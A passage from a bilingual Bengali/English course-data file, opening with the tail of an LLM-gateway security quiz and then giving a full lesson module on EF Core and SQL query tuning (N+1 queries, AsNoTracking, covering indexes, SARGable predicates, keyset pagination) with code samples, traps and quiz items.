          bn: "কর্মীরা প্রায়ই উইকি বা টিকিটে ভুলে API কী বা গ্রাহকের ফোন/কার্ড নাম্বার পেস্ট করে—Output DLP তা ইগ্রেসেই রেড্যাক্ট করে।",
          en: "Authorized internal wikis and tickets often contain accidental credentials or PII; Output DLP catches and redacts them before delivery.",
        },
      },
      {
        id: "rag-q5",
        question: {
          bn: "AI Gateway-তে প্রতি টেন্যান্টের রেট-লিমিট ও দৈনিক Token Budget ক্যাপ বসানো কোন OWASP LLM ঝুঁকি প্রতিরোধ করে?",
          en: "Enforcing per-tenant rate limits and daily token budgets in an AI Gateway directly mitigates which OWASP LLM risk?",
        },
        options: [
          { bn: "LLM10: Unbounded Consumption (Denial-of-Wallet / API বিল বিস্ফোরণ)", en: "LLM10: Unbounded Consumption (Denial-of-Wallet / resource exhaustion)" },
          { bn: "SQL Buffer Overflow", en: "SQL Buffer Overflow" },
          { bn: "ARP Cache Poisoning", en: "ARP Cache Poisoning" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "টোকেন বাজেট ও রেট-লিমিট না থাকলে একটি বাগি লুপ বা অ্যাটাকার কয়েক মিনিটেই হাজার হাজার ডলারের LLM API বিল উঠিয়ে দিতে পারে।",
          en: "Token quotas and rate limits stop abusive traffic or runaway loops from exhausting GPU capacity or draining API budgets.",
        },
      },
    ],
  },

  "efcore-sql-query-tuning": {
    primer: {
      title: {
        bn: "EF Core ও SQL Query Tuning-এর ৫টি মূল স্তম্ভ",
        en: "5 Core Concepts Behind High-Speed EF Core & SQL Tuning",
      },
      intro: {
        bn: "প্রোডাকশনে একটি API যখন ৩ সেকেন্ড সময় নেয়, বেশিরভাগ ক্ষেত্রেই দোষ CPU-র নয়—দোষ N+1 কুয়েরি স্টর্ম, অপ্রয়োজনীয় Change Tracking, বা B-Tree ইনডেক্স নষ্ট করা নন-SARGable `WHERE` ক্লজের! এই ৫টি ধারণা শিখলে যেকোনো ধীর কুয়েরি ১০০× দ্রুত করতে পারবে।",
        en: "When an API takes 3 seconds in production, the culprit is almost always an N+1 query storm, unnecessary ORM tracking, or a non-SARGable predicate defeating your B-Tree index. Master these five concepts.",
      },
      terms: [
        {
          term: "N+1 Query Storm",
          meaning: {
            bn: "১টি কুয়েরিতে Nটি প্যারেন্ট রো এনে, লুপের ভেতর প্রতিটির চাইল্ড রো আনতে আরও Nটি আলাদা SQL কুয়েরি চালানো (১০০ অর্ডারে ১০১ রাউন্ড-ট্রিপ!)।",
            en: "Executing 1 query for N parent rows followed by N separate loop queries for child rows (101 DB round trips for 100 orders).",
          },
        },
        {
          term: "AsNoTracking()",
          meaning: {
            bn: "রিড-অনলি কুয়েরিতে EF Core-এর Change Tracker স্ন্যাপশট বন্ধ রাখা—এতে RAM অ্যালোকেশন ও CPU খরচ নাটকীয়ভাবে কমে।",
            en: "Disables EF Core's Change Tracker snapshot dictionary for read-only queries, boosting throughput and cutting memory allocations.",
          },
        },
        {
          term: "Composite Index Leftmost-Prefix",
          meaning: {
            bn: "`(TenantId, Status, CreatedAt)` কম্পোজিট ইনডেক্স কেবল বাম দিক থেকে ক্রমানুসারে (`TenantId`, বা `TenantId + Status`) খুঁজলে Index Seek করে—শুধু `CreatedAt` দিলে নয়!",
            en: "A composite B-Tree index on `(A, B, C)` accelerates predicates starting from the left (`A`, `A+B`, `A+B+C`), not `C` alone.",
          },
        },
        {
          term: "Covering Index (INCLUDE)",
          meaning: {
            bn: "ইনডেক্সের লিফ পেজেই অতিরিক্ত কলাম (`INCLUDE (Total, Currency)`) রেখে দেওয়া, যাতে মূল টেবিলে না গিয়েই `Index Only Scan`-এ উত্তর মেলে।",
            en: "Storing extra non-key columns in B-Tree leaf pages via `INCLUDE (...)` so SQL satisfies the query with zero table heap lookups.",
          },
        },
        {
          term: "SARGable Predicate",
          meaning: {
            bn: "`WHERE` কলামে ফাংশন (`YEAR(CreatedAt) = 2026`) না বসিয়ে সরাসরি রেঞ্জ (`>= '2026-01-01' AND < '2027-01-01'`) লেখা, যাতে B-Tree Index Seek কাজ করে।",
            en: "Search ARGument-able predicates keep indexed columns bare on one side so the optimizer can use a B-Tree Index Seek instead of scanning.",
          },
        },
      ],
    },

    naiveExample: {
      heading: {
        bn: "পারফরম্যান্স ঘাতক: N+1 লুপ + Change Tracking + Non-SARGable `YEAR()`",
        en: "Performance Killer: N+1 Loop + Tracking + Non-SARGable `.Year == 2026`",
      },
      intro: {
        bn: "নিচের C# কোডটি দেখতে মাত্র ৮ লাইন এবং পরিষ্কার মনে হয়—কিন্তু ১০ লাখ অর্ডারের টেবিলে এটি ৫০১টি SQL কুয়েরি এবং ফুল টেবিল স্ক্যান চালিয়ে ডাটাবেস CPU ১০০% করে ফেলে!",
        en: "This clean-looking 8-line C# method silently triggers a Full Table Scan plus 501 database round trips and tracks thousands of unneeded entity snapshots.",
      },
      lang: "csharp",
      code: `// SLOW: Non-SARGable predicate + Tracking + N+1 lazy/loop queries!
public async Task<List<OrderSummary>> Get2026OrdersAsync(AppDbContext db, Guid tenantId)
{
    // 1. CreatedAt.Year == 2026 translates to DATE_PART('year', created_at) = 2026 -> Seq Scan!
    var orders = await db.Orders
        .Where(o => o.TenantId == tenantId && o.CreatedAt.Year == 2026)
        .Take(500)
        .ToListAsync(); // Tracked by ChangeTracker!

    var result = new List<OrderSummary>();
    foreach (var o in orders)
    {
        // 2. N+1 STORM: fires 500 extra SQL queries inside the loop!
        var itemCount = await db.OrderItems.CountAsync(i => i.OrderId == o.Id);
        result.Add(new OrderSummary(o.Id, o.Total, itemCount));
    }
    return result;
}`,
      output: `Executed 501 SQL queries in 1,480 ms (Heap allocated: 14.2 MB)
EXPLAIN: Seq Scan on orders (cost=0.00..28410.00 actual time=142.3ms rows=500)
         Filter: ((tenant_id = $1) AND (EXTRACT(year FROM created_at) = 2026))
         Rows Removed by Filter: 948,120`,
      whyItFailed: [
        {
          bn: "`o.CreatedAt.Year == 2026` ইনডেক্স করা কলামের ওপর ফাংশন চালানোয় ডাটাবেস B-Tree ইনডেক্স ব্যবহার করতে পারেনি—পুরো ১০ লাখ রো স্ক্যান করেছে!",
          en: "Wrapping `CreatedAt` in `.Year` made the predicate non-SARGable, forcing a Full Table Scan across ~1M rows.",
        },
        {
          bn: "`foreach` লুপের ভেতরে `CountAsync` কল করায় ৫০০টি অর্ডারের জন্য ৫০০টি আলাদা নেটওয়ার্ক রাউন্ড-ট্রিপ হয়েছে (N+1 Storm)।",
          en: "Issuing `CountAsync` inside the `foreach` loop triggered 500 extra network round trips (N+1 query storm).",
        },
        {
          bn: "`.AsNoTracking()` না থাকায় EF Core ৫০০টি পূর্ণ `Order` এনটিটির স্ন্যাপশট RAM-এ জমিয়ে রেখেছে যা কখনোই আপডেট হবে না।",
          en: "Without `.AsNoTracking()`, EF Core hydrated full entities and allocated change-tracker snapshots for read-only data.",
        },
      ],
    },

    microSteps: [
      {
        stepTitle: {
          bn: "ধাপ ১: `.Select()` প্রোজেকশন, `.Include()` ও `.AsSplitQuery()` দিয়ে N+1 ধ্বংস",
          en: "Step 1: Kill N+1 With `.Select()` Projections, `.Include()` & `.AsSplitQuery()`",
        },
        explain: {
          bn: "DTO-এর জন্য শুধু প্রয়োজনীয় কলাম `.Select()` করলে EF Core ১টি অপটিমাইজড SQL কুয়েরি বানায়। আর একাধিক 1-to-Many কালেকশন `.Include()` করলে কার্তেসীয় বিস্ফোরণ (Cartesian Explosion) ঠেকাতে `.AsSplitQuery()` ব্যবহার করো।",
          en: "Project straight into DTOs with `.Select()` to collapse N+1 into 1 lean SQL query; use `.AsSplitQuery()` whenever `.Include()` joins multiple collections.",
        },
        lang: "csharp",
        code: `// Single lean SQL query — 0 loop round trips, no SELECT *!
var summaries = await db.Orders
    .AsNoTracking()
    .Where(o => o.TenantId == tenantId && o.CreatedAt >= start && o.CreatedAt < end)
    .OrderByDescending(o => o.CreatedAt)
    .Take(500)
    .Select(o => new OrderSummary(o.Id, o.Total, o.Items.Count))
    .ToListAsync(ct);

// When eager-loading 2+ collections, split to prevent Cartesian Explosion:
var detailed = await db.Orders
    .AsNoTracking()
    .Include(o => o.Items)
    .Include(o => o.Payments)
    .AsSplitQuery()
    .FirstOrDefaultAsync(o => o.Id == orderId, ct);`,
        output: `Executed 1 SQL query in 3.8 ms (down from 501 queries / 1,480 ms -> 389x faster!)`,
        breakdown: [
          {
            bn: "৫০টি আইটেম ও ২০টি পেমেন্ট থাকলে একক `JOIN`-এ `50 * 20 = 1,000` ডুপ্লিকেট রো আসে; `.AsSplitQuery()` এটি ৩টি ছোট, পরিষ্কার কুয়েরিতে ভাগ করে নেয়।",
            en: "Joining two collections multiplies rows (`50 * 20 = 1,000` duplicates); `.AsSplitQuery()` avoids Cartesian Explosion cleanly.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ২: রিড-অনলি পাথে `AsNoTracking()` থ্রুপুট বৃদ্ধি",
          en: "Step 2: Unlock Read Throughput With `AsNoTracking()`",
        },
        explain: {
          bn: "ডিফল্টে EF Core প্রতিটি লোড করা এনটিটির আসল মানের কপি রেখে `DetectChanges()` চালায়। রিড-অনলি GET এন্ডপয়েন্টে `.AsNoTracking()` দিলে সিপিইউ ও জিসি চাপ অনেক কমে যায়।",
          en: "EF Core's Change Tracker allocates identity maps and original-value snapshots for every entity. Adding `.AsNoTracking()` eliminates that overhead on read-only queries.",
        },
        lang: "csharp",
        code: `// For a read-only CQRS DbContext, disable tracking globally:
optionsBuilder.UseQueryTrackingBehavior(QueryTrackingBehavior.NoTracking);

// Or per query (use WithIdentityResolution if duplicate parent refs matter):
var list = await db.Products
    .AsNoTracking()
    .Where(p => p.CategoryId == categoryId)
    .ToListAsync(ct);`,
        output: `Benchmark (10,000 rows): Tracked = 26.4 ms / 9.8 MB | AsNoTracking = 11.1 ms / 3.1 MB`,
        breakdown: [
          {
            bn: "বিশেষ নোট: `.Select()` দিয়ে শুধু DTO/প্রিমিটিভ প্রোজেক্ট করলে EF Core এমনিতেই ট্র্যাক করে না—তবুও `.AsNoTracking()` স্পষ্ট ইনটেন্ট বোঝাতে ভালো অভ্যাস।",
            en: "DTO projections already bypass tracking, while entity queries benefit massively from `.AsNoTracking()`.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৩: B-Tree Composite Index Leftmost-Prefix ও Covering `INCLUDE`",
          en: "Step 3: Design B-Tree Composite Indexes (Leftmost-Prefix & Covering `INCLUDE`)",
        },
        explain: {
          bn: "কলামের ক্রম অত্যন্ত গুরুত্বপূর্ণ: আগে Equality কলাম (`TenantId`), তারপর Range/Sort কলাম (`CreatedAt DESC`), এবং শেষে `INCLUDE (Total)` বসালে ডাটাবেস মূল টেবিল না ছুঁয়েই `Index Only Scan` করে!",
          en: "Order composite index keys by Equality first (`TenantId`), then Range/Sort (`CreatedAt DESC`), and attach read-only payload columns via `INCLUDE` for Index-Only Scans.",
        },
        lang: "csharp",
        code: `// EF Core Fluent API: Composite + Covering Index (SQL Server / Postgres)
modelBuilder.Entity<Order>()
    .HasIndex(o => new { o.TenantId, o.CreatedAt })
    .IsDescending(false, true)
    .IncludeProperties(o => new { o.Total, o.Status });

// Generates:
// CREATE INDEX IX_Orders_TenantId_CreatedAt
//   ON Orders (TenantId ASC, CreatedAt DESC) INCLUDE (Total, Status);`,
        output: `EXPLAIN: Index Only Scan using IX_Orders_TenantId_CreatedAt (Heap Fetches: 0, 0.42 ms)`,
        breakdown: [
          {
            bn: "Leftmost-Prefix নিয়ম: `(TenantId, CreatedAt)` ইনডেক্সে শুধু `WHERE CreatedAt >= ...` লিখলে ইনডেক্স সিক হবে না—কারণ প্রথম কলাম `TenantId` অনুপস্থিত!",
            en: "Leftmost-Prefix rule: querying `WHERE CreatedAt >= ...` without `TenantId` cannot seek this composite index efficiently.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৪: SARGable Predicate ও `EXPLAIN (ANALYZE, BUFFERS)` পড়া",
          en: "Step 4: Write SARGable Predicates & Read `EXPLAIN (ANALYZE, BUFFERS)`",
        },
        explain: {
          bn: "`YEAR(CreatedAt) = 2026` বা `LOWER(Email) = @e` ইনডেক্স ধ্বংস করে। কলামকে মুক্ত রেখে অর্ধ-খোলা রেঞ্জ (`>= start && < end`) লেখো এবং `EXPLAIN (ANALYZE, BUFFERS)` দিয়ে পেজ রিড যাচাই করো।",
          en: "Never wrap an indexed column in a function in `WHERE`. Rewrite year/date filters as half-open ranges and verify `Index Only Scan` + low buffer hits in `EXPLAIN (ANALYZE, BUFFERS)`.",
        },
        lang: "csharp",
        code: `// SARGable half-open date range -> enables B-Tree Index Seek!
var start = new DateTime(2026, 1, 1, 0, 0, 0, DateTimeKind.Utc);
var end = start.AddYears(1);

var count = await db.Orders
    .AsNoTracking()
    .CountAsync(o => o.TenantId == tenantId
                  && o.CreatedAt >= start
                  && o.CreatedAt < end, ct);`,
        output: `Index Only Scan using IX_Orders_TenantId_CreatedAt (actual time=0.05..0.38 ms rows=412)
  Index Cond: ((tenant_id = $1) AND (created_at >= '2026-01-01') AND (created_at < '2027-01-01'))
  Buffers: shared hit=4   <-- only 4 pages read instead of 12,800!`,
        breakdown: [
          {
            bn: "`Buffers: shared hit=4` মানে মাত্র ৪টি ৮KB পেজ পড়েই উত্তর পাওয়া গেছে—`Seq Scan`-এর ১২,৮০০ পেজের তুলনায় ৩,২০০× কম I/O!",
            en: "`Buffers: shared hit=4` proves only 4 pages were touched vs 12,800 pages during a sequential scan.",
          },
        ],
      },
    ],

    symbolWarning: {
      title: {
        bn: "SQL Execution Plan ও EF Core-এর ৪টি লাল-সবুজ সংকেত",
        en: "4 SQL Execution Plan & EF Core Signals to Watch",
      },
      items: [
        {
          symbol: "Seq Scan / Table Scan",
          context: { bn: "EXPLAIN ANALYZE সতর্কবার্তা", en: "Full Table Scan" },
          meaning: {
            bn: "টেবিলের প্রতিটি পেজ পড়া হচ্ছে (`O(N)`)—বড় টেবিলে এটি মিসিং ইনডেক্স বা নন-SARGable `WHERE`-এর স্পষ্ট লক্ষণ।",
            en: "Database reads every page in the table (`O(N)`)—usually signals a missing index or a non-SARGable predicate.",
          },
        },
        {
          symbol: "Index Only Scan",
          context: { bn: "EXPLAIN ANALYZE সেরা ফলাফল", en: "Covering Index Hit" },
          meaning: {
            bn: "Covering Index (`INCLUDE`) থেকে সরাসরি সব কলাম মিলে গেছে—মূল হিপ টেবিল পড়তেই হয়নি (`Heap Fetches: 0`)!",
            en: "All required columns came straight from index leaf pages with zero heap table lookups.",
          },
        },
        {
          symbol: "AsSplitQuery()",
          context: { bn: "EF Core মাল্টি-Include", en: "Cartesian Guard" },
          meaning: {
            bn: "একাধিক 1-to-Many `.Include()` একসাথে করলে ডুপ্লিকেট রো বিস্ফোরণ আটকাতে আলাদা SQL কুয়েরি চালায়।",
            en: "Splits multi-collection `Include` queries so joined rows do not multiply exponentially.",
          },
        },
        {
          symbol: "YEAR(col) = 2026",
          context: { bn: "নন-SARGable অ্যান্টি-প্যাটার্ন", en: "Index Killer" },
          meaning: {
            bn: "কলামে ফাংশন বসালে অপটিমাইজার B-Tree অর্ডার কাজে লাগাতে পারে না; এর বদলে `col >= '2026-01-01' AND col < '2027-01-01'` লেখো।",
            en: "Applying a function to an indexed column prevents B-Tree seeks; always rewrite as a bare-column range.",
          },
        },
      ],
    },

    expressionInspector: [
      {
        expr: ".AsNoTracking().Select(o => new Dto(...))",
        type: "EF Core Read Path",
        value: "1 SQL, 0 Tracking",
        explanation: {
          bn: "একই সাথে Change Tracking, `SELECT *` ও N+1 তিনটি সমস্যাই এক লাইনে সমাধান করে।",
          en: "Simultaneously eliminates Change Tracker overhead, `SELECT *`, and N+1 queries in one expression.",
        },
      },
      {
        expr: "INDEX (TenantId, CreatedAt) INCLUDE (Total)",
        type: "Covering Composite Index",
        value: "Index-Only Scan",
        explanation: {
          bn: "বাম থেকে ডানে Equality -> Range ক্রম মেনে এবং `INCLUDE`-এ পেলোড রেখে হিপ লুকআপ শূন্যে নামায়।",
          en: "Follows Equality-then-Range leftmost prefix and covers `Total` directly in index leaf pages.",
        },
      },
      {
        expr: "CreatedAt >= @start && CreatedAt < @end",
        type: "SARGable Range",
        value: "O(log N) Seek",
        explanation: {
          bn: "অর্ধ-খোলা রেঞ্জ মধ্যরাত (`23:59:59.999`) বাগ এড়ায় এবং B-Tree Index Seek সক্রিয় রাখে।",
          en: "Half-open interval avoids millisecond boundary bugs while enabling exact B-Tree Index Seeks.",
        },
      },
      {
        expr: "EXPLAIN (ANALYZE, BUFFERS)",
        type: "Postgres Diagnostic",
        value: "Actual Time + I/O",
        explanation: {
          bn: "অনুমান নয়—আসল রানটাইম, স্ক্যান করা রো সংখ্যা এবং পড়া ডিস্ক/শেয়ার্ড বাফার পেজ দেখায়।",
          en: "Reveals real execution time, estimated-vs-actual row skew, and exact 8 KB page buffer reads.",
        },
      },
    ],

    traps: [
      {
        title: {
          bn: "Trap 1: একাধিক কালেকশনে `.Include()` চালিয়ে Cartesian Explosion তৈরি করা",
          en: "Trap 1: Multi-Collection `.Include()` Without `.AsSplitQuery()` (Cartesian Explosion)",
        },
        severity: "perf",
        lang: "csharp",
        incorrectCode: `// Single JOIN multiplies 40 Items x 25 AuditLogs = 1,000 duplicated rows per Order!
var orders = await db.Orders
    .AsNoTracking()
    .Include(o => o.Items)
    .Include(o => o.AuditLogs)
    .Take(100)
    .ToListAsync();`,
        errorOutput: `PERF ALERT: 100,000 redundant rows transferred over network (185 MB) for 100 orders!`,
        correctCode: `// AsSplitQuery executes 3 compact queries with zero row multiplication
var orders = await db.Orders
    .AsNoTracking()
    .Include(o => o.Items)
    .Include(o => o.AuditLogs)
    .AsSplitQuery()
    .Take(100)
    .ToListAsync();`,
        explanation: {
          bn: "একই SQL `LEFT JOIN`-এ দুটি আলাদা 1-to-Many টেবিল জুড়লে রো সংখ্যা গুণ হয়ে বিস্ফোরিত হয়। `.AsSplitQuery()` বা `.Select()` ব্যবহার করো।",
          en: "Joining sibling 1-to-many collections in one SQL statement multiplies rows (`M * K`). Add `.AsSplitQuery()` or split projections.",
        },
      },
      {
        title: {
          bn: "Trap 2: ইনডেক্স করা কলামে SQL ফাংশন বসানো (`EXTRACT(YEAR ...)` / `LOWER(email)`)",
          en: "Trap 2: Wrapping an Indexed Column in a Function (Destroying Index Seeks)",
        },
        severity: "perf",
        lang: "rust",
        incorrectCode: `// Non-SARGable! Ignores B-Tree index on (tenant_id, created_at)
let rows = sqlx::query!(
    "SELECT id, total FROM orders WHERE tenant_id = $1 AND EXTRACT(YEAR FROM created_at) = 2026",
    tenant_id
).fetch_all(&pool).await?;`,
        errorOutput: `EXPLAIN: Seq Scan / Index Filter discarded 820,000 rows (actual time=640.2 ms)`,
        correctCode: `// SARGable half-open range -> fast B-Tree Index Seek!
let rows = sqlx::query!(
    "SELECT id, total FROM orders WHERE tenant_id = $1 AND created_at >= $2 AND created_at < $3",
    tenant_id, start_2026, start_2027
).fetch_all(&pool).await?;`,
        explanation: {
          bn: "কলামের ওপর `EXTRACT` বা `LOWER` চালালে প্রতিটি রো-তে ফাংশন ক্যালকুলেট না করে মিলানো যায় না—ফলে B-Tree সিক ভেঙে যায়। রেঞ্জ বা এক্সপ্রেশন ইনডেক্স ব্যবহার করো।",
          en: "Functions on indexed columns prevent direct B-Tree traversal. Use SARGable ranges for dates or functional indexes (`LOWER(email)`) for text.",
        },
      },
      {
        title: {
          bn: "Trap 3: C লুপের ভেতর প্রতিটি রো-র জন্য আলাদা `SELECT` চালানো (Raw N+1)",
          en: "Trap 3: Firing Per-Row Child `SELECT` Statements Inside a C Loop (N+1)",
        },
        severity: "perf",
        lang: "c",
        incorrectCode: `// N+1 in raw SQLite: prepares & steps 1,000 separate child queries!
for (int i = 0; i < order_count; i++) {
    sqlite3_prepare_v2(db, "SELECT name FROM customers WHERE id = ?1", -1, &stmt, NULL);
    sqlite3_bind_int64(stmt, 1, orders[i].customer_id);
    sqlite3_step(stmt);
    sqlite3_finalize(stmt);
}`,
        errorOutput: `PERF: 1,001 SQLite prepares + 1,001 B-Tree lookups -> 48.6 ms instead of 0.9 ms`,
        correctCode: `// Collapse into ONE JOIN query prepared once!
const char *sql =
    "SELECT o.id, c.name FROM orders o "
    "JOIN customers c ON c.id = o.customer_id "
    "WHERE o.tenant_id = ?1 LIMIT 1000;";`,
        explanation: {
          bn: "N+1 শুধু ORM-এর সমস্যা নয়—কাঁচা C/SQLite কোডেও লুপে আলাদা `SELECT` চালালে পার্সিং, প্ল্যানিং ও লুকআপ খরচ N গুণ বেড়ে যায়।",
          en: "N+1 isn't unique to ORMs—running per-row child selects in a C loop pays N× parse/plan/lookup overhead compared to a single `JOIN`.",
        },
      },
    ],

    advancedDive: {
      heading: {
        bn: "সিনিয়র টিউনিং: Keyset Pagination, Compiled Queries ও Execution Plan পড়া",
        en: "Senior Tuning: Keyset Pagination, EF Compiled Queries & Plan Skew",
      },
      intro: {
        bn: "ইনডেক্স ও N+1 ঠিক করার পর বড় সিস্টেমে পরবর্তী দুই ঘাতক হলো গভীর `OFFSET` পেজিনেশন এবং হট পাথে বারবার LINQ ট্রান্সলেশন ওভারহেড।",
        en: "Once N+1 and indexes are fixed, the next production bottlenecks are deep `OFFSET` pagination and repeated LINQ expression compilation on hot paths.",
      },
      blocks: [
        {
          title: {
            bn: "১. ধীর `Skip(500000)` বনাম `O(log N)` Keyset (Seek) Pagination",
            en: "1. Replace Slow `OFFSET 500000` With `O(log N)` Keyset Pagination",
          },
          body: {
            bn: "`OFFSET 500000 LIMIT 20` চালালে ডাটাবেসকে প্রথমে ৫,০০,০২০টি রো পড়ে প্রথম ৫ লাখ ফেলে দিতে হয়! Keyset Pagination শেষ দেখা `(CreatedAt, Id)` কার্সার ব্যবহার করে সরাসরি পরের ২০টি রো সিক করে।",
            en: "`OFFSET 500000` forces SQL to scan and discard 500,000 rows on every page flip. Keyset pagination seeks directly after the last seen `(CreatedAt, Id)` cursor in constant `O(log N)` time.",
          },
          lang: "csharp",
          code: `// O(log N) Keyset Pagination — instant even on page 25,000!
var nextPage = await db.Orders
    .AsNoTracking()
    .Where(o => o.TenantId == tenantId
             && (o.CreatedAt < lastCreatedAt
                 || (o.CreatedAt == lastCreatedAt && o.Id < lastId)))
    .OrderByDescending(o => o.CreatedAt)
    .ThenByDescending(o => o.Id)
    .Take(20)
    .Select(o => new OrderDto(o.Id, o.CreatedAt, o.Total))
    .ToListAsync(ct);`,
        },
        {
          title: {
            bn: "২. `EXPLAIN (ANALYZE, BUFFERS)`-এ Row Estimate Skew ধরা",
            en: "2. Spotting Row Estimate Skew & Stale Statistics in `EXPLAIN ANALYZE`",
          },
          body: {
            bn: "যদি প্ল্যানে `rows=10` অনুমান করে কিন্তু `actual rows=450000` দেখায়, তবে ডাটাবেসের স্ট্যাটিস্টিকস পুরোনো হয়ে গেছে—ফলে অপটিমাইজার ভুল `Nested Loop` বেছে নেয়। Postgres-এ `ANALYZE orders;` (SQL Server-এ `UPDATE STATISTICS`) চালালে প্ল্যান ঠিক হয়ে যায়।",
            en: "Huge gaps between estimated `rows` and `actual rows` reveal stale statistics causing bad Nested Loop plans. Refresh stats (`ANALYZE table` / `UPDATE STATISTICS`) and inspect `Buffers` + `Sort Method: external merge Disk`.",
          },
        },
      ],
      checklist: [
        {
          bn: "লুপের ভেতর সব কুয়েরি বাদ দিয়ে `.Select()` প্রোজেকশন, `JOIN`, বা মাল্টি-কালেকশনে `.AsSplitQuery()` ব্যবহার করো।",
          en: "Eliminate N+1 loops using `.Select()` projections, `JOIN`s, or `.AsSplitQuery()` for multi-collection includes.",
        },
        {
          bn: "প্রতিটি রিড-অনলি EF Core এন্ডপয়েন্টে `.AsNoTracking()` ও `CancellationToken` পাস করো।",
          en: "Apply `.AsNoTracking()` and pass `CancellationToken` on every read-only EF Core query.",
        },
        {
          bn: "কম্পোজিট ইনডেক্সে Equality -> Range (Leftmost-Prefix) ক্রম মানো এবং হট রিডে `INCLUDE` দিয়ে Covering Index বানাও।",
          en: "Design composite indexes in Equality-then-Range leftmost-prefix order and add `INCLUDE` columns for Index-Only Scans.",
        },
        {
          bn: "`WHERE` ক্লজ SARGable রাখো এবং প্রোডাকশনে নেওয়ার আগে `EXPLAIN (ANALYZE, BUFFERS)` দিয়ে পেজ রিড যাচাই করো।",
          en: "Keep predicates SARGable and verify Index Seeks + low buffer reads via `EXPLAIN (ANALYZE, BUFFERS)` before shipping.",
        },
      ],
    },

    practicePrompt: {
      title: {
        bn: "মিনি চ্যালেঞ্জ: একটি ধীর EF Core কুয়েরি টিউন করো",
        en: "Mini Challenge: Tune a Slow EF Core Reporting Query",
      },
      prompt: {
        bn: "`db.Invoices.Where(i => i.TenantId == tid && i.IssuedAt.Year == 2026).ToListAsync()`-কে টিউন করো যাতে: (১) SARGable রেঞ্জ হয়, (২) `AsNoTracking()` + DTO `.Select()` থাকে, এবং (৩) এর জন্য সেরা Covering Composite Index-এর SQL মন্তব্যে লেখো।",
        en: "Refactor `db.Invoices.Where(i => i.TenantId == tid && i.IssuedAt.Year == 2026).ToListAsync()` to be SARGable, `AsNoTracking()`, projected into `InvoiceDto(Id, IssuedAt, Amount)`, and specify the optimal covering composite index.",
      },
      hint: {
        bn: "রেঞ্জ হবে `>= 2026-01-01` ও `< 2027-01-01`, আর ইনডেক্স হবে `(TenantId, IssuedAt DESC) INCLUDE (Amount)`।",
        en: "Use a half-open `[2026-01-01, 2027-01-01)` range and `CREATE INDEX ... ON Invoices (TenantId, IssuedAt DESC) INCLUDE (Amount)`.",
      },
      lang: "csharp",
      sampleSolution: `// Optimal Covering Index:
// CREATE INDEX IX_Invoices_Tenant_Issued ON Invoices (TenantId, IssuedAt DESC) INCLUDE (Amount);

public async Task<List<InvoiceDto>> Get2026InvoicesAsync(AppDbContext db, Guid tid, CancellationToken ct)
{
    var start = new DateTime(2026, 1, 1, 0, 0, 0, DateTimeKind.Utc);
    var end = start.AddYears(1);

    return await db.Invoices
        .AsNoTracking()
        .Where(i => i.TenantId == tid && i.IssuedAt >= start && i.IssuedAt < end)
        .OrderByDescending(i => i.IssuedAt)
        .Take(100)
        .Select(i => new InvoiceDto(i.Id, i.IssuedAt, i.Amount))
        .ToListAsync(ct);
}`,
    },

    nextBridge: {
      text: {
        bn: "তুমি এখন জানো কীভাবে B-Tree Index Seek, Covering Index এবং SARGable কুয়েরি SQL-কে শতগুণ দ্রুত করে। **কিন্তু ডিস্কের ভেতরে B-Tree পেজ স্প্লিট আর Write-Heavy LSM-Tree + WAL ঠিক কীভাবে কাজ করে?** চলো দেখি B-Tree vs LSM-Tree & WAL চ্যাপ্টারে!",
        en: "You now know how to tune queries for B-Tree Index Seeks and Covering Indexes. **Next: look under the storage engine hood** to compare B-Trees, LSM-Trees, and Write-Ahead Logs.",
      },
      nextSlug: "btree-vs-lsm-wal",
      nextTitle: {
        bn: "B-Tree বনাম LSM-Tree ও WAL",
        en: "B-Tree vs LSM-Tree & WAL",
      },
    },

    extraTradeoffs: [
      {
        label: { bn: "N+1 ও Cartesian নিয়ন্ত্রণ", en: "N+1 & Cartesian Control" },
        c: { bn: "ম্যানুয়াল SQL `JOIN`—কোনো হিডেন লেজি-লোডিং নেই", en: "Explicit SQL `JOIN`—no hidden lazy loading" },
        rust: { bn: "`sqlx` স্পষ্ট `JOIN` ও কম্পাইল-টাইম রো ম্যাপিং", en: "`sqlx` explicit `JOIN` + compile-time mapping" },
        csharp: { bn: "EF Core `.Select()` / `.AsSplitQuery()` (লেজি-লোডিং এড়াও)", en: "EF Core `.Select()` / `.AsSplitQuery()` (avoid lazy load)" },
      },
      {
        label: { bn: "ট্র্যাকিং ও মেমোরি ওভারহেড", en: "Tracking & Memory Overhead" },
        c: { bn: "শূন্য ট্র্যাকিং—সরাসরি স্ট্রাক্টে রো কপি", en: "Zero tracking—direct row-to-struct mapping" },
        rust: { bn: "শূন্য ট্র্যাকিং—ডিরেক্ট স্ট্রাক্ট ডিসিরিয়ালাইজেশন", en: "Zero tracking—direct struct deserialization" },
        csharp: { bn: "ডিফল্টে ট্র্যাকিং চালু; রিডে `.AsNoTracking()` জরুরি", en: "Tracked by default; add `.AsNoTracking()` on reads" },
      },
      {
        label: { bn: "এক্সিকিউশন প্ল্যান ডায়াগনস্টিকস", en: "Execution Plan Diagnostics" },
        c: { bn: "SQLite `EXPLAIN QUERY PLAN` / `EXPLAIN ANALYZE` বিশ্লেষণ", en: "`EXPLAIN QUERY PLAN` / `EXPLAIN ANALYZE`" },
        rust: { bn: "সার্ভার `EXPLAIN (ANALYZE, BUFFERS)` + `tracing`", en: "Postgres `EXPLAIN (ANALYZE, BUFFERS)` + `tracing`" },
        csharp: { bn: "`.ToQueryString()`, MiniProfiler ও SQL এক্সিকিউশন প্ল্যান", en: "`.ToQueryString()` + MiniProfiler + SQL Exec Plans" },
      },
    ],

    extraQuiz: [
      {
        id: "ef-q3",
        question: {
          bn: "একটি টেবিলে `(TenantId, Status, CreatedAt)` কম্পোজিট B-Tree ইনডেক্স থাকলে নিচের কোন `WHERE` ক্লজটি Leftmost-Prefix নিয়ম মেনে Index Seek করতে পারবে?",
          en: "Given a composite B-Tree index on `(TenantId, Status, CreatedAt)`, which `WHERE` clause satisfies the Leftmost-Prefix rule for an Index Seek?",
        },
        options: [
          { bn: "`WHERE CreatedAt >= '2026-01-01'` (প্রথম কলাম `TenantId` ছাড়া)", en: "`WHERE CreatedAt >= '2026-01-01'` (omitting `TenantId`)" },
          { bn: "`WHERE TenantId = @tid AND Status = 'Paid'`", en: "`WHERE TenantId = @tid AND Status = 'Paid'`" },
